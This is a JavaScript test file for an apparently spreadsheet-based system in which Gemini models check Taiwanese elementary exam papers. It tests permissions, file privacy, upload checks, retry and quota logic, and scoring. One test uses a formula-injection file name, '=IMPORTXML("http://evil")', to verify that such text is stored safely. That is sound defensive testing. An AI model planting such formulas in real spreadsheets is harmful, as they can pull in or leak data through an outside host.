// node test/run-tests.js
const assert = require('assert');
const { makeEnv, pdf, docx, Blob, OWNER } = require('./harness');

const T1 = 'teacher1@mail.lres.tc.edu.tw';
const T2 = 'teacher2@mail.lres.tc.edu.tw';
const SELF = { self18: '完全做到', self19: '完全做到', self20: '完全做到' };
const tests = [];
const test = (name, fn) => tests.push([name, fn]);

const PAGES = [{ full: '/9j/AAAA', parts: ['/9j/BBBB', '/9j/CCCC'], wide: true }];
const Q = (no, over) => ({ section: '一', no, type: '選擇', text: '題目' + no, points: 50, unit: '第一課', level: '記憶', scope: '範圍內', evidence: '第一課 p3', reason: '有教', intentionalError: false, ...over });
/** Answers each prompt by the shape of the requested schema */
function goodAi(over = {}) {
  return (body) => {
    const props = body.response_format.schema.properties;
    if (props.units) return { json: { units: [{ unit: '第一課', inScope: true, points: ['甲'], keywords: ['乙'], pages: '1-5' }, { unit: '第九課', inScope: true, points: ['丙'], keywords: [], pages: '90' }] } };
    if (props.questions) return { json: { questions: over.questions || [Q('一-1'), Q('一-2', { unit: '第二課' })] } };
    if (props.checklist) return { json: { checklist: over.checklist || [{ id: 1, result: '完全做到', note: 'ok' }], findings: [] } };
    if (props.answers) return { json: { answers: over.answers || [] } };
    if (props.reviews) return { json: { reviews: over.reviews || Array.from({ length: 20 }, (_, i) => ({ id: i + 1, recheck: 'r', verdict: '成立', reason: 'ok' })) } };
    return { json: { findings: over.findings || [] } };
  };
}
function setup() {
  const e = makeEnv();
  e.api.menuSetup();
  e.state.props.GEMINI_API_KEY = 'SECRET-KEY';
  e.state.ai = goodAi();
  e.sid = e.api.apiSaveSession({ name: '第二次定期評量' });
  e.assign = (o) => e.api.apiSaveAssignment({ sessionId: e.sid, grade: '四', subject: '國語', teacher: 'teacher1', units: '第一課,5\n第二課,5', ...o });
  e.a1 = e.assign();
  e.a2 = e.assign({ subject: '數學', teacher: T2 });
  e.uploadOnly = (user, assignmentId, file = pdf()) => e.as(user, () => e.api.apiUploadExam({ assignmentId, file, ...SELF }));
  e.upload = (user, assignmentId, file) => {
    const r = e.uploadOnly(user, assignmentId, file);
    e.as(user, () => { e.api.apiExamPdf(r.versionId); e.api.apiAttachPages(r.versionId, PAGES); });
    return r;
  };
  return e;
}
const version = (e, id) => e.plain(e.api.find_('考卷版本', id));

// ---------- 權限 ----------
test('teachers only see their own assignments', () => {
  const e = setup();
  e.upload(T1, e.a1); e.upload(T2, e.a2);
  const b1 = e.plain(e.as(T1, () => e.api.apiBoot()));
  assert.deepStrictEqual(b1.mine.map((a) => a.id), [e.a1]);
  assert.strictEqual(b1.mine[0].versions.length, 1);
  assert.deepStrictEqual(b1.sessions, []);
  assert.ok(!JSON.stringify(b1).includes(T2) && !JSON.stringify(b1).includes(e.a2));
});

test('a teacher cannot download, upload to, or probe another teacher\'s exam', () => {
  const e = setup();
  const { versionId } = e.upload(T1, e.a1);
  assert.ok(e.as(T1, () => e.api.apiDownloadExam(versionId)).data);
  const msg = (fn) => { try { e.as(T2, fn); } catch (x) { return x.message; } return 'NO ERROR'; };
  assert.strictEqual(msg(() => e.api.apiDownloadExam(versionId)), msg(() => e.api.apiDownloadExam('V-nope')));
  assert.strictEqual(msg(() => e.api.apiDownloadExam(versionId)), '找不到這份考卷');
  assert.throws(() => e.upload(T2, e.a1), /找不到這份考卷/);
  assert.strictEqual(msg(() => e.api.apiExamPdf(versionId)), '找不到這份考卷');
  assert.strictEqual(msg(() => e.api.apiAttachPages(versionId, PAGES)), '找不到這份考卷');
  // the owner cannot swap the images either once checking has started
  assert.throws(() => e.as(T1, () => e.api.apiAttachPages(versionId, PAGES)), /已經開始檢查/);
});

test('every browser-callable function refuses teachers unless it is on the teacher list', () => {
  const e = setup();
  const { versionId } = e.upload(T1, e.a1);
  e.state.web = true;
  const teacherOk = ['doGet', 'apiBoot', 'apiUploadExam', 'apiDownloadExam', 'apiExamPdf', 'apiAttachPages'];
  const open = e.names.filter((n) => !n.endsWith('_') && !teacherOk.includes(n));
  assert.ok(open.length >= 10);
  const before = JSON.stringify(e.state.sheets);
  for (const n of open) {
    for (const user of [T2, T1]) {
      assert.throws(() => e.as(user, () => e.api[n](versionId, versionId)), /沒有權限|Cannot call getUi/, n);
    }
  }
  assert.strictEqual(JSON.stringify(e.state.sheets), before);
  assert.throws(() => e.as('', () => e.api.apiBoot()), /無法辨識/);
});

test('teachers do not receive findings or internal errors', () => {
  const e = setup();
  e.state.ai = () => ({ code: 400, raw: { error: { message: 'internal detail' } } });
  e.upload(T1, e.a1); e.api.runQueue();
  const b = JSON.stringify(e.as(T1, () => e.api.apiBoot()));
  assert.ok(!b.includes('internal detail') && b.includes('檢查中'));
});

test('extra checkers come from ADMIN_EMAILS', () => {
  const e = setup();
  e.state.props.ADMIN_EMAILS = 'teacher2, x@y.tw';
  assert.ok(e.as(T2, () => e.api.apiSession(e.sid)));
});

test('the teacher cannot be swapped once an exam is uploaded', () => {
  const e = setup();
  e.upload(T1, e.a1);
  assert.throws(() => e.assign({ id: e.a1, teacher: T2 }), /不能改命題教師/);
  e.assign({ id: e.a1, units: '第一課,3\n第二課,7' });
  assert.deepStrictEqual(e.plain(e.api.unitsOf_(e.a1)).map((u) => u.periods), [3, 7]);
});

// ---------- 檔案 ----------
test('files are forced private even when the domain default is shared', () => {
  const e = setup();
  e.state.publicByDefault = true;
  const { versionId } = e.upload(T1, e.a1);
  assert.strictEqual(e.state.files[version(e, versionId)['檔案ID']].sharing, 'PRIVATE');
  e.state.sharingStuck = true;
  const n = Object.keys(e.state.files).length;
  assert.throws(() => e.upload(T1, e.a1), /無法把檔案設為私人/);
  Object.values(e.state.files).slice(n).forEach((f) => assert.ok(f.trashed));
});

test('upload checks content, size, self-check and session state', () => {
  const e = setup();
  assert.throws(() => e.upload(T1, e.a1, new Blob('MZ..', 'application/pdf', 'x.pdf')), /只接受 PDF 或 docx/);
  assert.throws(() => e.upload(T1, e.a1, docx({ 'xl/workbook.xml': 'x' }, 'a.docx')), /只接受/);
  assert.throws(() => e.upload(T1, e.a1, new Blob('', '', 'x.pdf')), /空的/);
  assert.throws(() => e.api.checkUpload_(pdf('x.pdf', 'y'.repeat(50)), 10), /超過上限/);
  assert.throws(() => e.as(T1, () => e.api.apiUploadExam({ assignmentId: e.a1, file: pdf() })), /自我檢核/);
  e.api.apiSaveSession({ id: e.sid, name: '第二次定期評量', open: false });
  assert.throws(() => e.upload(T1, e.a1), /已關閉/);
});

test('new versions keep the old file and cancel its pending check', () => {
  const e = setup();
  const v1 = e.upload(T1, e.a1).versionId;
  const r = e.upload(T1, e.a1);
  assert.strictEqual(r.no, 2);
  assert.strictEqual(version(e, v1)['狀態'], '已被新版取代');
  assert.ok(!e.state.files[version(e, v1)['檔案ID']].trashed);
  assert.deepStrictEqual(e.plain(e.api.rows_('工作佇列')).map((j) => j['狀態']), ['取消', '等待']);
  assert.strictEqual(e.state.triggers.filter((t) => t.kind === 'once:runQueue').length, 1);
});

test('text that looks like a formula is stored as text', () => {
  const e = setup();
  e.upload(T1, e.a1, pdf('=IMPORTXML("http://evil").pdf')); // Sheet fake rejects formulas
  e.state.ai = goodAi({ findings: [{ no: '一-1', category: '錯字', severity: '必改', original: '=1+1', problem: '+x', suggestion: '=A1', confidence: '高' }] });
  e.api.runQueue();
  assert.strictEqual(e.api.rows_('修改建議').filter((f) => f['原文'] === '=1+1').length, 1);
});

// ---------- 佇列與 AI ----------
test('a full check produces questions, blueprint, findings and a 20-item checklist', () => {
  const e = setup();
  e.api.apiUploadTextbook({ assignmentId: e.a1, file: pdf('book.pdf') });
  const { versionId } = e.upload(T1, e.a1);
  e.api.runQueue();
  assert.strictEqual(version(e, versionId)['狀態'], '待檢查者確認');
  const r = e.plain(e.api.apiResult(versionId));
  assert.strictEqual(r.questions.length, 2);
  assert.strictEqual(r.blueprint.total.actual, 100);
  assert.deepStrictEqual(r.checklist.map((c) => c.id), Array.from({ length: 20 }, (_, i) => i + 1));
  assert.strictEqual(r.checklist[14].result, '完全做到');
  assert.deepStrictEqual(r.findings, []);
  const digests = e.plain(e.api.rows_('教材重點'));
  assert.deepStrictEqual(digests.map((d) => d['在範圍內']), ['是', '否']); // unit list decides, not the model
  assert.strictEqual(e.state.mails.length, 1);
  assert.ok(!JSON.stringify(e.state.mails).includes('題目一'));
  assert.strictEqual(e.state.props.RUNNER_UNTIL, undefined);
  assert.strictEqual(e.state.triggers.filter((t) => t.kind.startsWith('once')).length, 0);
});

test('Gemini requests are not stored and the key only travels in the header', () => {
  const e = setup();
  e.upload(T1, e.a1); e.api.runQueue();
  assert.strictEqual(e.state.fetches.length, 4);
  for (const f of e.state.fetches) {
    assert.strictEqual(f.body.store, false);
    assert.strictEqual(f.opt.headers['x-goog-api-key'], 'SECRET-KEY');
    assert.ok(!f.url.includes('SECRET') && !f.opt.payload.includes('SECRET'));
    assert.ok(!f.opt.payload.includes('teacher1'), 'teacher account must not be sent');
  }
  assert.ok(!JSON.stringify(e.state.sheets).includes('SECRET'));
  assert.strictEqual(e.api.rows_('用量紀錄')[0]['估計費用USD'], '0.0375'); // 10000*1.5 + 3000*7.5 per 1M
});

test('busy errors keep retrying with the backup model in turn, then the exam is marked failed and can be rerun', () => {
  const e = setup();
  e.state.ai = () => ({ code: 503, raw: { error: { message: 'busy' } } });
  const { versionId } = e.upload(T1, e.a1);
  e.api.runQueue();
  assert.strictEqual(e.state.fetches.length, 10);
  assert.deepStrictEqual(e.state.fetches.slice(0, 3).map((f) => f.body.model), ['gemini-3.6-flash', 'gemini-3.6-flash', 'gemini-helium']);
  assert.deepStrictEqual(e.state.fetches.slice(0, 5).map((f) => f.body.service_tier), [undefined, 'priority', undefined, 'priority', undefined]);
  assert.strictEqual(version(e, versionId)['狀態'], '檢查失敗');
  assert.match(version(e, versionId)['說明'], /503/);
  e.state.ai = goodAi();
  e.api.apiRerun('考卷', versionId); e.api.runQueue();
  assert.strictEqual(version(e, versionId)['狀態'], '待檢查者確認');
  assert.strictEqual(e.plain(e.api.apiResult(versionId)).questions.length, 2);
});

test('the AI sees page images, never the PDF with its hidden text layer', () => {
  const e = setup();
  e.upload(T1, e.a1); e.api.runQueue();
  for (const f of e.state.fetches) {
    const media = f.body.input.filter((x) => x.type !== 'text');
    assert.deepStrictEqual(media.map((x) => [x.type, x.data, x.resolution]), [['image', '/9j/AAAA', 'high'], ['image', '/9j/BBBB', 'ultra_high'], ['image', '/9j/CCCC', 'ultra_high']]);
    assert.match(f.body.input[4].text, /右半/);
  }
});

test('checking starts only when the page images arrive, and the checker can supply them', () => {
  const e = setup();
  const { versionId } = e.uploadOnly(T1, e.a1);
  e.api.runQueue();
  assert.strictEqual(e.state.fetches.length, 0);
  assert.throws(() => e.api.apiRerun('考卷', versionId), /頁面影像/);
  for (const bad of [[], [{ full: 'x', parts: [] }], [{ full: '/9j/A<', parts: [] }], Array(13).fill(PAGES[0]), null]) {
    assert.throws(() => e.api.apiAttachPages(versionId, bad), /頁/);
  }
  e.api.apiAttachPages(versionId, PAGES); e.api.runQueue();
  assert.strictEqual(version(e, versionId)['狀態'], '待檢查者確認');
  assert.strictEqual(e.state.files[version(e, versionId)['頁面影像ID']].sharing, 'PRIVATE');
});

test('solving finds broken questions, and the review drops wrong findings and corrects the checklist', () => {
  const e = setup();
  const ans = (no, issue) => ({ no, work: 'w', answer: 'a', issue, original: 'o' + no, problem: 'p' + no, suggestion: 's', confidence: '高' });
  const all = Array.from({ length: 17 }, (_, i) => ({ id: i + 1, result: '完全做到', note: 'ok' }));
  e.state.ai = goodAi({
    answers: [ans('一-1', '前後矛盾'), ans('一-2', '無解'), ans('一-3', '沒有問題'), ans('一-4', '看不清楚'), ans('一-5', '前後矛盾')],
    reviews: [{ id: 1, recheck: 'r', verdict: '成立', reason: 'x' }, { id: 2, recheck: 'r', verdict: '不成立', reason: '算錯' }],
    checklist: all,
  });
  const { versionId } = e.upload(T1, e.a1); e.api.runQueue();
  const r = e.plain(e.api.apiResult(versionId));
  assert.deepStrictEqual(r.findings.filter((f) => f.category === '答案爭議').map((f) => [f.no, f.severity, f.confidence]), [['一-1', '必改', '高'], ['一-5', '建議', '低']]);
  assert.deepStrictEqual(r.rejected.map((f) => [f.no, f.why]), [['一-2', '算錯']]);
  const item = (id) => r.checklist.find((c) => c.id === id);
  assert.strictEqual(item(10).result, '部分做到');
  assert.match(item(10).note, /一-1、一-5/);
  assert.strictEqual(item(7).result, '完全做到');
  assert.strictEqual(r.checklist.length, 20);
  const review = e.state.fetches.map((f) => f.body).find((b) => b.response_format.schema.properties.reviews);
  assert.match(review.input[review.input.length - 1].text, /標頭[^]*第二次定期評量/);
});

test('priority retries are priced higher unless Google downgraded them', () => {
  const cost = (headers) => {
    const e = setup();
    const good = goodAi();
    e.state.ai = (b, n) => (n === 1 ? { code: 503, raw: {} } : { ...good(b), headers });
    e.upload(T1, e.a1); e.api.runQueue();
    return e.api.rows_('用量紀錄')[0]['估計費用USD'];
  };
  assert.strictEqual(cost({ 'x-gemini-service-tier': 'priority' }), '0.0675');
  assert.strictEqual(cost({ 'X-Gemini-Service-Tier': 'standard' }), '0.0375');
});

test('page numbers come from the textbook digest, not from the model', () => {
  const e = makeEnv();
  const fix = (evidence, over) => e.plain(e.api.normalizeQuestions_([Q('一-1', { evidence, ...over })], [{ name: '第一課' }], ['記憶'], [{ 單元名稱: '第一課', 頁碼: '76-83' }]))[0];
  assert.strictEqual(fix('第一課 生字「烙」（頁76）').evidence, '第一課 生字「烙」（單元頁碼 76-83）');
  assert.strictEqual(fix('單元9 分數 頁碼 115-130').evidence, '單元9 分數（單元頁碼 76-83）');
  assert.strictEqual(fix('第一課 p3').evidence, '第一課（單元頁碼 76-83）');
  assert.strictEqual(fix('第 12 頁 插圖').evidence, '插圖（單元頁碼 76-83）');
  assert.strictEqual(fix('第10課 2頁內容').evidence, '第10課 2頁內容（單元頁碼 76-83）');
  const loose = fix('基礎詞彙', { unit: '未對應' });
  assert.strictEqual(loose.scope, '無法判斷');
  assert.strictEqual(loose.evidence, '基礎詞彙');
});

test('questions without a unit are listed once for the checker', () => {
  const e = setup();
  e.state.ai = goodAi({ questions: [Q('一-1'), Q('一-2', { unit: '未對應' }), Q('一-3', { unit: '未對應', points: 0.0001 })] });
  const { versionId } = e.upload(T1, e.a1); e.api.runQueue();
  const r = e.plain(e.api.apiResult(versionId)).findings.filter((f) => f.category === '範圍' && /對不上/.test(f.problem));
  assert.deepStrictEqual(r.map((f) => [f.no, f.severity]), [['一-2、一-3', '參考']]);
});

test('a question that continues in another column or page is reported and marks checklist item 17', () => {
  const e = setup();
  e.state.ai = goodAi({ questions: [Q('一-1', { start: '2-1', end: '2-2' }), Q('一-2', { start: '2-2', end: '2-2' }), Q('一-3', { points: 0.0001, start: '1-2', end: '2-1' }), Q('一-4', { points: 0.0001, start: '第2頁', end: '2-1' })],
    checklist: Array.from({ length: 17 }, (_, i) => ({ id: i + 1, result: '完全做到', note: 'ok' })) });
  const { versionId } = e.upload(T1, e.a1); e.api.runQueue();
  const r = e.plain(e.api.apiResult(versionId));
  assert.deepStrictEqual(r.findings.filter((f) => f.category === '排版').map((f) => [f.no, f.problem.slice(0, 5)]), [['一-1', '同一題跨欄'], ['一-3', '同一題跨頁']]);
  assert.strictEqual(r.checklist.find((c) => c.id === 17).result, '部分做到');
  assert.strictEqual(r.checklist.find((c) => c.id === 16).result, '完全做到');
});

test('a busy AI is not called again until the waiting time is over', () => {
  const e = setup();
  const taipei = (ms) => new Date(ms + 8 * 3600e3).toISOString().slice(0, 19).replace('T', ' ');
  e.state.clock = taipei(Date.now());
  e.state.ai = () => ({ code: 503, raw: { error: { message: 'busy' } } });
  const { versionId } = e.upload(T1, e.a1);
  e.api.runQueue(); e.api.runQueue();
  assert.strictEqual(e.state.fetches.length, 1);
  assert.strictEqual(version(e, versionId)['狀態'], '檢查中');
  assert.match(e.api.jobStatus_(e.api.rows_('工作佇列')[0]), /忙線/);
  const job = e.api.rows_('工作佇列')[0];
  e.api.update_('工作佇列', job['工作ID'], { 更新時間: taipei(Date.now() - 3 * 60e3) });
  e.state.ai = goodAi();
  e.api.runQueue();
  assert.strictEqual(version(e, versionId)['狀態'], '待檢查者確認');
});

test('a timeout is treated as busy, a bad request stops at once', () => {
  const e = setup();
  e.state.ai = () => { throw new Error('逾時'); };
  const a = e.upload(T1, e.a1).versionId;
  e.api.runQueue();
  assert.strictEqual(e.state.fetches.length, 10);
  assert.match(version(e, a)['說明'], /逾時/);
  e.state.fetches.length = 0;
  e.state.ai = () => ({ code: 400, raw: { error: { message: 'bad' } } });
  e.upload(T2, e.a2); e.api.runQueue();
  assert.strictEqual(e.state.fetches.length, 1);
});

const models = (e) => e.state.fetches.map((f) => f.body.model + (f.body.service_tier ? '+' : ''));
const daily = { code: 429, raw: { error: { message: 'quota', details: [{ quotaId: 'GenerateRequestsPerDayPerProjectPerModel-FreeTier' }] } } };

test('a model whose daily quota is used up is skipped at once and used again after the reset', () => {
  const e = setup();
  const good = goodAi();
  e.state.ai = (b) => (b.model === 'gemini-3.6-flash' ? daily : good(b));
  const { versionId } = e.upload(T1, e.a1); e.api.runQueue();
  assert.strictEqual(version(e, versionId)['狀態'], '待檢查者確認');
  assert.strictEqual(models(e)[0], 'gemini-3.6-flash');
  assert.ok(models(e).length > 3 && models(e).slice(1).every((m) => m === 'gemini-helium'));
  assert.ok(Object.values(JSON.parse(e.state.props.AI_SKIP))[0] > Date.now() + 60e3);
  e.state.props.AI_SKIP = JSON.stringify({ 'gemini-3.6-flash': Date.now() - 1 });
  e.state.fetches.length = 0; e.state.ai = good;
  e.api.apiRerun('考卷', versionId); e.api.runQueue();
  assert.strictEqual(models(e)[0], 'gemini-3.6-flash');
});

test('when every model is out of quota the exam waits without failing, then continues', () => {
  const e = setup();
  e.state.ai = () => daily;
  const { versionId } = e.upload(T1, e.a1);
  e.api.runQueue(); e.api.runQueue();
  assert.deepStrictEqual(models(e), ['gemini-3.6-flash', 'gemini-helium', 'gemini-4-hydrogen', 'gemini-3.8-flash']);
  const job = e.api.rows_('工作佇列')[0];
  assert.deepStrictEqual([job['狀態'], job['嘗試次數']], ['等待', '0']);
  assert.match(e.api.jobStatus_(job), /額度用完/);
  e.state.props.AI_SKIP = '{}'; e.state.ai = goodAi();
  e.api.runQueue();
  assert.strictEqual(version(e, versionId)['狀態'], '待檢查者確認');
});

test('a rejected backup model or priority service is skipped, not fatal', () => {
  const e = setup();
  const good = goodAi();
  e.state.ai = (b, n) => (b.service_tier || b.model === 'gemini-helium' ? { code: 400, raw: {} } : n <= 1 || b.model === 'gemini-3.6-flash' ? { code: 503, raw: {} } : good(b));
  const { versionId } = e.upload(T1, e.a1); e.api.runQueue();
  assert.strictEqual(version(e, versionId)['狀態'], '待檢查者確認');
  assert.ok(models(e).filter((m) => m === 'gemini-helium').length <= 1);
});

test('an exam waits until its own textbook is ready, other subjects do not', () => {
  const e = setup();
  const now = new Date(Date.now() + 8 * 3600e3).toISOString().slice(0, 19).replace('T', ' ');
  e.state.clock = now;
  e.api.apiUploadTextbook({ assignmentId: e.a1, file: pdf('book.pdf') });
  const mine = e.upload(T1, e.a1).versionId;
  const other = e.upload(T2, e.a2).versionId;
  const good = goodAi();
  e.state.ai = (b) => (b.response_format.schema.properties.units ? { code: 503, raw: {} } : good(b));
  e.api.runQueue();
  assert.strictEqual(version(e, mine)['狀態'], '檢查中');
  assert.strictEqual(e.api.rows_('逐題分析').filter((q) => q['版本ID'] === mine).length, 0);
  assert.strictEqual(version(e, other)['狀態'], '待檢查者確認');
});

test('rerun replaces results instead of duplicating them', () => {
  const e = setup();
  const { versionId } = e.upload(T1, e.a1);
  e.api.runQueue(); e.api.apiRerun('考卷', versionId); e.api.runQueue();
  const r = e.plain(e.api.apiResult(versionId));
  assert.strictEqual(r.questions.length, 2);
  assert.strictEqual(r.checklist.length, 20);
});

test('missing key and spending cap stop without calling the AI', () => {
  const e = setup();
  delete e.state.props.GEMINI_API_KEY;
  const { versionId } = e.upload(T1, e.a1); e.api.runQueue();
  assert.match(version(e, versionId)['說明'], /金鑰/);
  e.state.props.GEMINI_API_KEY = 'k';
  e.api.update_('設定', '每月費用上限USD', { 值: '0' });
  e.api.apiRerun('考卷', versionId); e.api.runQueue();
  assert.match(version(e, versionId)['說明'], /上限/);
  assert.strictEqual(e.state.fetches.length, 0);
});

test('a version replaced during the AI call does not write results', () => {
  const e = setup();
  const v1 = e.upload(T1, e.a1).versionId;
  let swapped = false; const good = goodAi();
  e.state.ai = (b) => { if (!swapped) { swapped = true; e.upload(T1, e.a1); } return good(b); };
  e.api.runQueue();
  assert.strictEqual(e.api.where_('逐題分析', '版本ID', v1).length, 0);
  assert.strictEqual(version(e, v1)['狀態'], '已被新版取代');
  assert.strictEqual(e.api.where_('考卷版本', '狀態', '待檢查者確認').length, 1);
});

test('a second runner does nothing, and interrupted jobs resume', () => {
  const e = setup();
  const { versionId } = e.upload(T1, e.a1);
  e.state.props.RUNNER_UNTIL = String(Date.now() + 60000);
  e.api.runQueue();
  assert.strictEqual(e.state.fetches.length, 0);
  delete e.state.props.RUNNER_UNTIL;
  const job = e.api.rows_('工作佇列')[0];
  e.api.update_('工作佇列', job['工作ID'], { 狀態: '執行中' }); // killed mid-step
  e.api.runQueue();
  assert.strictEqual(version(e, versionId)['狀態'], '待檢查者確認');
});

test('docx exams are converted, measured, and quotes are verified', () => {
  const e = setup();
  const p = (t, sz) => `<w:p><w:r><w:rPr><w:rFonts w:eastAsia="標楷體"/><w:sz w:val="${sz}"/></w:rPr><w:t>${t}</w:t></w:r></w:p>`;
  const file = docx({ 'word/document.xml': p('小明再見到老師', 20) + p('大', 40), 'word/styles.xml': '<w:docDefaults><w:sz w:val="24"/></w:docDefaults>' });
  const f = (original) => ({ no: '一-1', category: '錯字', severity: '必改', original, problem: 'p', suggestion: 's', confidence: '高' });
  e.state.ai = goodAi({ findings: [f('小明 再見到'), f('憑空捏造的句子')] });
  const { versionId } = e.upload(T1, e.a1, file);
  e.api.runQueue();
  const r = e.plain(e.api.apiResult(versionId));
  assert.deepStrictEqual(r.findings.filter((x) => x.category === '錯字').map((x) => x.confidence), ['高', '低']);
  assert.ok(r.findings.some((x) => x.category === '排版' && /10 pt/.test(x.problem)));
  const v = version(e, versionId);
  assert.notStrictEqual(v['PDF檔案ID'], v['檔案ID']);
  assert.strictEqual(e.state.files[v['PDF檔案ID']].sharing, 'PRIVATE');
  assert.strictEqual(Buffer.from(e.api.apiExamPdf(versionId), 'base64').slice(0, 4).toString(), '%PDF');
});

test('intentional-error questions are passed to the proofreading step', () => {
  const e = setup();
  e.state.ai = goodAi({ questions: [Q('一-1'), Q('三-2', { intentionalError: true })] });
  e.upload(T1, e.a1); e.api.runQueue();
  assert.match(e.state.fetches[1].body.input.pop().text, /故意出錯.*三-2/);
});

// ---------- 計算 ----------
test('ideal points follow teaching periods and flag differences at the threshold', () => {
  const e = makeEnv();
  const units = [{ name: 'A', periods: 5 }, { name: 'B', periods: 15 }];
  const qs = [{ unit: 'A', level: '記憶', points: 30 }, { unit: 'B', level: '了解', points: 60 }, { unit: 'X', level: '', points: 10 }];
  const bp = e.plain(e.api.blueprint_(units, qs, ['記憶', '了解'], 5));
  assert.deepStrictEqual(bp.rows.map((r) => [r.unit, r.ideal, r.actual, r.diff, r.warn]), [['A', 25, 30, 5, true], ['B', 75, 60, -15, true], ['未對應', null, 10, null, false]]);
  assert.strictEqual(bp.total.levels['記憶'].points, 30);
  assert.strictEqual(e.api.computedFindings_(bp, qs, 5).filter((f) => f.category === '配分').length, 2);
});

test('fractional points add up to 100 without a false alarm', () => {
  const e = makeEnv();
  const qs = Array.from({ length: 40 }, (_, i) => ({ no: String(i), unit: 'A', level: '記憶', points: 2.5, scope: '範圍內' }));
  const bp = e.api.blueprint_([{ name: 'A', periods: 0 }], qs, ['記憶'], 5);
  assert.strictEqual(bp.total.actual, 100);
  assert.strictEqual(e.api.computedFindings_(bp, qs, 5).length, 0);
  assert.strictEqual(e.api.computedFindings_(e.api.blueprint_([{ name: 'A' }], qs.slice(1), ['記憶'], 5), qs.slice(1), 5)[0].severity, '必改');
});

test('unit list parsing', () => {
  const e = makeEnv();
  assert.deepStrictEqual(e.plain(e.api.parseUnits_('第一課 美麗島,5\n\n二、乘法，4節\n角度\t3')),
    [{ name: '第一課 美麗島', periods: 5 }, { name: '二、乘法', periods: 4 }, { name: '角度', periods: 3 }]);
  assert.deepStrictEqual(e.plain(e.api.parseUnits_('一、一億以內的數')), [{ name: '一、一億以內的數', periods: 0 }]);
  assert.throws(() => e.api.parseUnits_('A,5\nB'), /全部填寫/);
  assert.throws(() => e.api.parseUnits_('A,5\nA,5'), /重複/);
  assert.throws(() => e.api.parseUnits_(' \n'), /至少/);
});

test('docx text drops ruby annotations and duplicate text boxes', () => {
  const e = makeEnv();
  const xml = '<w:p><w:r><w:ruby><w:rt><w:r><w:t>ㄍㄨㄛˊ</w:t></w:r></w:rt><w:rubyBase><w:r><w:t>國</w:t></w:r></w:rubyBase></w:ruby></w:r></w:p>'
    + '<mc:AlternateContent><mc:Choice><w:p><w:r><w:t>A&amp;B</w:t></w:r></w:p></mc:Choice><mc:Fallback><w:p><w:r><w:t>A&amp;B</w:t></w:r></w:p></mc:Fallback></mc:AlternateContent>';
  assert.strictEqual(e.api.docxText_(xml).trim(), '國\nA&B');
});

test('math uses its own cognitive columns', () => {
  const e = setup();
  e.state.ai = goodAi({ questions: [Q('一-1', { level: '程序知識', points: 100 })] });
  const { versionId } = e.upload(T2, e.a2);
  e.api.runQueue();
  const schema = e.state.fetches[0].body.response_format.schema;
  assert.deepStrictEqual(schema.properties.questions.items.properties.level.enum, ['程序知識', '概念理解', '應用解題']);
  assert.strictEqual(e.plain(e.api.apiResult(versionId)).blueprint.total.levels['程序知識'].points, 100);
});

let failed = 0;
for (const [name, fn] of tests) {
  try { fn(); console.log('ok   ' + name); } catch (e) { failed++; console.log('FAIL ' + name + '\n     ' + (e.stack || e).split('\n').slice(0, 6).join('\n     ')); }
}
console.log(`\n${tests.length - failed} / ${tests.length} passed`);
process.exit(failed ? 1 : 0);
